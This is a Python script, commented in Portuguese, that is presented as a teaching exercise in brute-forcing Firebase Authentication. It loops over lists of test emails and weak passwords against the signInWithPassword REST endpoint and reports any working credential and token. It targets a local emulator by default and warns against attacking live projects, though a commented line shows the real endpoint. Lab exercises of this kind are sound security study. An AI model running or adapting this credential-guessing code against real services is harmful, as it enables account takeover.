#!/usr/bin/env python3
# arquivo: firebase_bruteforce.py  (renomeie este .txt para .py antes de rodar)
"""
firebase_bruteforce.py
----------------------
Teste de forca bruta DIDATICO contra o Firebase Authentication,
executado OBRIGATORIAMENTE contra o EMULADOR LOCAL (127.0.0.1:9099).

Por que nao usar Hydra aqui: apps com Firebase nao enviam a senha para o
proprio servidor; eles chamam a API REST do Google
(identitytoolkit.googleapis.com/accounts:signInWithPassword). Portanto nao
existe um "formulario HTML" para o Hydra montar a requisicao.

Para transformar isso em alvo de estudo, sobe-se o Firebase Auth Emulator:

    npm install -g firebase-tools
    firebase login
    firebase init emulators           # marcar Authentication (+ Firestore)
    firebase emulators:start --only auth,firestore
    # Emulador em http://127.0.0.1:9099  (a chave "fake" e ignorada localmente)

Depois: python3 firebase_bruteforce.py

ATENCAO LEGAL: nao aponte este script para o projeto hospedado. Atacar
infraestrutura do Google viola os termos de uso, sofre rate limiting e nao
e Ethical Hacking. Use SEMPRE o emulador local.
"""

import time
import requests

# ----------------------------------------------------------------------
# CONFIGURACAO
# ----------------------------------------------------------------------
# EMULADOR LOCAL (padrao e recomendado)
URL = ("http://127.0.0.1:9099/"
       "identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=fake-key")

# ----- Se (e somente se) for usar o EMULADOR, mantenha a URL acima -----
# Para o projeto REAL, a URL seria (NAO RECOMENDADO):
# URL = ("https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword"
#        "?key=SUA_API_KEY_PUBLICA")

EMAILS = [
    "admin@teste.com",
    "user1@teste.com",
    "aplicado@teste.com",
]
SENHAS = [
    "admin123",
    "123456",
    "senha",
    "admin",
    "qwerty",
    "1234",
    "admin1234",
]

PAUSA = 0.3   # segundos entre tentativas


def cabecalhos_emulador() -> dict:
    """Cabecalho que sinaliza ao emulador que a requisicao e local."""
    return {
        "Content-Type": "application/json",
        "X-Firebase-Auth-Emulator": "true",
    }


def atacar() -> None:
    sess = requests.Session()
    headers = cabecalhos_emulador()
    tentativas = 0

    for email in EMAILS:
        for senha in SENHAS:
            tentativas += 1
            corpo = {
                "email": email,
                "password": senha,
                "returnSecureToken": True,
            }

            try:
                resposta = sess.post(URL, json=corpo, headers=headers, timeout=10)
            except requests.RequestException as erro:
                print(f"[!] Erro de conexao: {erro}")
                print("    O emulador esta rodando? (firebase emulators:start)")
                return

            if resposta.status_code == 200:
                dados = resposta.json()
                print(f"\n[+] SUCESSO -> {email} : {senha}")
                print(f"    idToken recebido (inicio): {dados.get('idToken', '')[:40]}...")
                print(f"    tentativas: {tentativas}")
                return

            # 400 = credenciais invalidas (EMAIL_NOT_FOUND / INVALID_PASSWORD)
            try:
                codigo = resposta.json().get("error", {}).get("message", "ERRO")
            except ValueError:
                codigo = f"HTTP {resposta.status_code}"

            print(f"[-] {tentativas:03d}  {email}:{senha}  ->  {codigo}")
            time.sleep(PAUSA)

    print(f"\n[i] Nenhuma credencial encontrada em {tentativas} tentativas.")
    print("    Dica: crie usuarios de teste fracos no emulador para o exercicio.")


if __name__ == "__main__":
    print("=" * 66)
    print(" Forca bruta em Firebase Authentication - SOMENTE EMULADOR LOCAL")
    print(f" Alvo: {URL}")
    print("=" * 66)
    atacar()
